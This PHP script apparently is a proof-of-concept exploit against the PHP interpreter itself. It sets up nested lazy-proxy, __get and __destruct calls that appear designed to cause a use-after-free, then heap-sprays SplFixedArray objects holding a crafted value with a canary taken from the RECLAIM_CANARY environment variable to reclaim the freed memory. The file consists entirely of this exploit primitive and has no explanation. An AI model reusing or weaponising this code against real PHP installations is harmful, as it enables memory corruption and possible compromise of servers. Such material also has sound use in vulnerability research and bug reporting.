<?php
error_reporting(0);

$canary_hex = getenv('RECLAIM_CANARY');
$canary = $canary_hex ? hex2bin($canary_hex) : str_repeat("\x41", 4);
$packed = "\x02\x00\x00\x00" . $canary;
$spray_val = unpack("q", $packed)[1];
$spray_arr = [];

class Sprayer {
    public static int $count = 0;
    public function __destruct() {
        if (self::$count >= 20000) return;
        global $spray_val, $spray_arr;
        for ($i = 0; $i < 500; $i++) {
            $sfa = new SplFixedArray(2);
            $sfa[0] = $spray_val;
            unset($sfa[1]);
            $spray_arr[] = $sfa;
            self::$count++;
        }
    }
}

class A {
    public $_;
    public function __get($n) {
        global $obj, $spray_val, $spray_arr;
        $obj->f ??= $r =& $this->b;
        $sprayer = new Sprayer();
        static $a = $a;
        $ $v = $z;
        $this->$ $v &= $z;
        $this->$ $v &= $obj->$n;
    }
}

gc_disable();
register_shutdown_function(function() { exit(0); });

$rc = new ReflectionClass(A::class);
$obj = $rc->newLazyProxy(fn() => new A);
$rc->initializeLazyObject($obj);
@var_dump($obj->p);
